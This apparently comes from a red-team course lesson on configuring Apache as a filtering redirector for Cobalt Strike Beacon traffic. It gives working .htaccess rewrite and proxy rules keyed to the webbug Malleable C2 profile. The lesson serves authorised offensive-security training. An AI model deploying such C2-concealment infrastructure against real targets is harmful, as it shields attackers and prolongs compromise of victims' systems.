# Apache

Apache is predominantly a web server but it has modules that allows it to redirect and proxy traffic based on conditional rules.  This lets operators inspect the incoming request and redirect it to different places depending on its properties.  For example, forward it to the team server if the request matches the C2 profile; otherwise forward it to a benign page, return a 404, or drop it entirely.

All you have to do for the initial setup, is install apache and enable the _rewrite_, _proxy_, and _proxy_http_ modules.

```
$ sudo apt install apache2
$ sudo a2enmod rewrite proxy proxy_http
```

Next, modify the default configuration file at `/etc/apache2/sites-enabled/000-default.conf`, and add the following underneath the closing `</VirtualHost>` tag:

```xml
<Directory /var/www/html/>
    Options Indexes FollowSymLinks MultiViews
    AllowOverride All
    Require all granted
</Directory>
```

Finally, create an `.htaccess` file inside `/var/www/html` and add the following content:

```
RewriteEngine on
RewriteRule ^.*$ http://10.0.0.5%{REQUEST_URI} [P]
```

The syntax for a RewriteRule is `pattern` `substitution` `[flags]`.

In this example, we're using the regex pattern `^.*$` which matches any request, and then substituting it with the IP address of the team server.  The `[P]` flag tells Apache to proxy the request (and response) rather than sending a redirect.  This means the Apache server itself will forward the request to the team server and then relays the response back, which is completely transparent to the caller.

Restart Apache to activate the new configuration.

```
$ sudo systemctl restart apache2
```

If you generate and execute a new payload, the Beacon should appear as normal.

![image](image removed)

However, the real power in Apache is the ability to be selective over when and where to forward traffic.  Currently, we can throw arbitrary HTTP requests at the redirector and they'll all be proxied through to the team server.  We don't want this, as it defeats the purpose of using a redirector in the first place.  We only want to forward traffic to the team server that matches the C2 profile.

Changes to the .htaccess file can be made on the fly, without needing to restart Apache for them to take effect.  My recommendation is to leave a Beacon checking in while you make modifications and if the Beacon stops checking in, then you know you've made a mistake.

The default profile being used in the course lab is based on the [webbug](https://github.com/Cobalt-Strike/Malleable-C2-Profiles/blob/master/normal/webbug.profile) profile.  This lesson will walk through how to lock Apache down as per this profile, but the concepts can be applied to any profile.

## URIs

This profile uses `__utm.gif` for GET requests (check-in) and `___utm.gif` for POST requests (sending output).  The first thing we can change is to only proxy traffic to the team server for these specific HTTP methods and URIs.

You can chain multiple rewrite conditions (RewriteCond) so that all must match before the RewriteRule is triggered.  I like to think of these as condition groups.

```
RewriteEngine on

RewriteCond %{REQUEST_METHOD} GET [NC]
RewriteCond %{REQUEST_URI} ^/__utm.gif$
RewriteRule ^.*$ http://10.0.0.5%{REQUEST_URI} [P,L]

RewriteCond %{REQUEST_METHOD} POST [NC]
RewriteCond %{REQUEST_URI} ^/___utm.gif$
RewriteRule ^.*$ http://10.0.0.5%{REQUEST_URI} [P,L]

RewriteRule ^.*$ - [R=404,L]
```

Let's break down each line.

- Line 3 reads the `REQUEST_METHOD` variable and checks it against the string "GET".  The `NC` flag means 'nocase' so that GET, get, gEt, etc, all match.
- Line 4 reads the `REQUEST_URI` variable and checks it against the string "/__utm.gif".  I like to be quite explicit about start and end of line matches to reduce the chance of partial match shenanigans.
- If both lines 3 and 4 match, the rewrite rule on line 5 will trigger.  The `P` flag tells Apache to proxy the request and the `L` flag ('last') tells Apache not to process any more rules after this.
- Lines 7-9 are the same, but check for POST and "/___utm.gif".
- Rule 11 is a 'catch all'.  If neither of the above rules are triggered, then Apache will send a generic 404 (not found) response.

> [!INFO] Info
> Check that Beacon is still checking in after saving these changes.  Also run a test command (like `getuid`) to ensure POST requests were not broken either.  If you see `[+] host called home, sent: n bytes` in the console but you don't receive output, then there's an issue with the POST rewrite rule.

## Query strings

In addition to the URIs, we can also check the query strings (i.e. the parameters and their values) against what's expected from the profile.  Since Beacon metadata (for `http-get` requests) and the Beacon ID (for `http-post` requests) may be contained here, we need to use regex in the appropriate places.

The client settings for http-get adds 6 parameters with static values to the URL, and a final parameter called utmcc that will contain the metadata.

```c
client {
	parameter "utmac" "UA-2202604-2";
	parameter "utmcn" "1";
	parameter "utmcs" "ISO-8859-1";
	parameter "utmsr" "1280x1024";
	parameter "utmsc" "32-bit";
	parameter "utmul" "en-US";

	metadata {
		netbios;
		prepend "__utma";
		parameter "utmcc";
	}
}
```

The entire query string will look something like this:

```
utmac=UA-2202604-2&utmcn=1&utmcs=ISO-8859-1&utmsr=1280x1024&utmsc=32-bit&utmul=en-US&utmcc=__utmailbpjhikccllnpgomfjjiikmoiidlmhd
```

Similarly, the client settings for http-post provides the Beacon ID in the utmac parameter, and a further 5 parameters with static values.

```
client {
	id {
		prepend "UA-220";
		append "-2";
		parameter "utmac";
	}

	parameter "utmcn" "1";
	parameter "utmcs" "ISO-8859-1";
	parameter "utmsr" "1280x1024";
	parameter "utmsc" "32-bit";
	parameter "utmul" "en-US";
}
```

This query string will look like this:

```
utmac=UA-22049931-2&utmcn=1&utmcs=ISO-8859-1&utmsr=1280x1024&utmsc=32-bit&utmul=en-US
```

Putting this together into the htaccess rule:

```
RewriteEngine on

RewriteCond %{REQUEST_METHOD} GET [NC]
RewriteCond %{REQUEST_URI} ^/__utm.gif$
RewriteCond %{QUERY_STRING} ^utmac=UA-2202604-2&utmcn=1&utmcs=ISO-8859-1&utmsr=1280x1024&utmsc=32-bit&utmul=en-US&utmcc=__utma(.*)$
RewriteRule ^.*$ http://10.0.0.5%{REQUEST_URI} [P,L]

RewriteCond %{REQUEST_METHOD} POST [NC]
RewriteCond %{REQUEST_URI} ^/___utm.gif$
RewriteCond %{QUERY_STRING} ^utmac=UA-220[0-9]+-2&utmcn=1&utmcs=ISO-8859-1&utmsr=1280x1024&utmsc=32-bit&utmul=en-US$
RewriteRule ^.*$ http://10.0.0.5%{REQUEST_URI} [P,L]

RewriteRule ^.*$ - [R=404,L]
```

## X-Forwarded-For

You may notice in the screenshot above that the 'external' IP address of the Beacon appears to be that of the redirector.  Proxies like Apache will set the **X-Forwarded-For** header in the forwarded request, which the team server can use to determine the true originating IP instead.  To enable this, simply set the `http-config.trust_x_forwarded_for` option in Malleable C2 to `true`.

```
http-config {
   set trust_x_forwarded_for "true";
}
```

This only requires a reboot of the team server to take effect, you don't need to rebuild your payloads or change the redirector configuration.
